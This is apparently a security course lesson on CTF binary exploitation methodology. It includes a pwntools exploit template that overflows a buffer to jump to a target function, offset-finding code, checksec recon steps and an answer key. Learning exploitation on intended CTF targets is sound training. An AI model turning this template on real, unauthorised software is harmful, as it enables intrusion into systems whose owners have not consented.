---
title: CTF Practice and Methodology
status: draft
level: intermediate
time: 120 min
created: 2026-12-20
prerequisites: [05-reverse-engineering/lessons/02-format-strings-and-heap]
tools: [pwntools, gdb, radare2, one_gadget]
lab-safe: yes
---

# Module D.07: CTF Practice and Methodology

> After this lesson you have a repeatable pwn workflow, a pwntools exploit template, and a plan for progressing through beginner and intermediate challenges legally.

## 1. Concept

**CTF** (capture the flag) challenges are deliberately vulnerable binaries provided for you to exploit — the legal, intended playground for everything in Track D. A pwn challenge is solved with a method, not luck:

1. **Recon:** `file`, `checksec`, run it, read the strings/decompile.
2. **Find the bug:** where does input reach memory unsafely?
3. **Pick the technique:** based on protections (D.04) — overflow, ret2libc/ROP (D.05), format string (D.06).
4. **Get a leak** if ASLR/PIE/canary require one.
5. **Build the chain** and test locally.
6. **Run remotely** against the challenge server; capture the flag.

## 2. Why it matters

- **Defender's view:** solving these teaches exactly what unsafe code enables, which sharpens code review and hardening judgment.
- **Attacker's view:** CTFs are where exploit-dev skill is built safely and legally, with no real victim.

## 3. The pwntools template

A reusable skeleton (the repo has one at `exploits/template.py`):

```python
#!/usr/bin/env python3
from pwn import *

elf = context.binary = ELF('./chall')      # sets arch/bits automatically
libc = ELF('./libc.so.6', checksec=False)   # if provided
context.log_level = 'info'

gs = '''
break main
continue
'''
def start():
    if args.REMOTE:                          # ./solve.py REMOTE HOST PORT
        return remote(sys.argv[2], int(sys.argv[3]))
    if args.GDB:
        return gdb.debug(elf.path, gdbscript=gs)
    return process(elf.path)

io = start()

offset = 72                                  # find with a cyclic pattern
payload  = flat({ offset: elf.sym.win })     # example: jump to win()
io.sendlineafter(b'> ', payload)
io.interactive()
```

Finding the offset with pwntools:

```python
io.sendline(cyclic(200))
io.wait()
core = io.corefile
log.info('offset = %d', cyclic_find(core.read(core.rsp, 8)))
```

## 4. Demonstration

*Against the repo's own `samples/advanced_vuln` (has a `secret_function`), reproducing the D.03 writeup with the template.* Recon then solve:

```bash
file samples/advanced_vuln
checksec --file=samples/advanced_vuln          # No canary, NX off, No PIE: easiest case
nm samples/advanced_vuln | grep -i secret       # target address
```

Because there is no PIE, `secret_function`'s address is fixed, and with no canary a straight overflow to the return address works — no leak needed. That is the gentlest possible pwn and the right first challenge. Harder challenges add a canary (needs a leak, D.06), NX (needs ROP, D.05), or PIE (needs a code leak, D.04).

## 5. Hands-on practice

1. Solve `samples/advanced_vuln` with the template (jump to `secret_function`).
2. Re-solve `exploits/rop/` and `exploits/buffer-overflow/` examples using the template structure.
3. Register on a legal platform (pwn.college, picoCTF, ROP Emporium, HackTheBox) and solve two beginner pwn challenges.
4. Keep a solve log: bug, protections, technique, offset, final chain.
5. Write one challenge up in `14-documentation/writeups/` following the existing writeups' format.

## 6. Verification

- [ ] I solved a local challenge end to end with the template.
- [ ] I solved two external beginner challenges on a legal platform.
- [ ] I wrote up one solve.
- [ ] My method (recon → bug → technique → leak → chain) is written down.

## 7. Check yourself

1. Why is a no-PIE, no-canary, NX-off binary the easiest first target?
2. When do you *need* an information leak before building the chain?
3. What does `cyclic`/`cyclic_find` do for you?
4. Why are CTF binaries the right place to practise all of Track D?

## 8. Ethics and safety note

CTF binaries and the platforms that host them grant permission to exploit them — that is what makes this legal. Follow each platform's rules (no attacking their infrastructure, no sharing flags). Never take these techniques to software or systems you do not own. The skill transfers to authorised work (Track E, OSCP) only under that same permission.

## 9. Documentation

Keep solve scripts in `exploits/` and `practice/ctf/`, writeups in `14-documentation/writeups/`. Commit:

```bash
git add -A && git commit -m "rev-eng: complete D.07 (ctf practice)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| Works locally, fails remote | Different libc/offsets | Use the provided libc; find its base via a leak |
| No corefile for cyclic_find | Core dumps disabled | `ulimit -c unlimited`, or read RSP in gdb |
| `one_gadget` constraints fail | Registers not satisfied | Pick another gadget or set up the constraints |

## Further reading

- pwn.college; picoCTF; ROP Emporium; HackTheBox; the pwntools tutorials; the existing writeups in `14-documentation/writeups/`

## Answers

1. The target address is fixed (no PIE) and a straight overflow reaches the return address (no canary, and NX is irrelevant when you jump to existing code).
2. When ASLR/PIE randomise addresses or a canary guards the stack — you must leak the real value first.
3. `cyclic` generates a non-repeating pattern; `cyclic_find` tells you the exact overflow offset from the crashing value.
4. They are provided expressly for exploitation, so every technique is practised legally against a real, intended target.
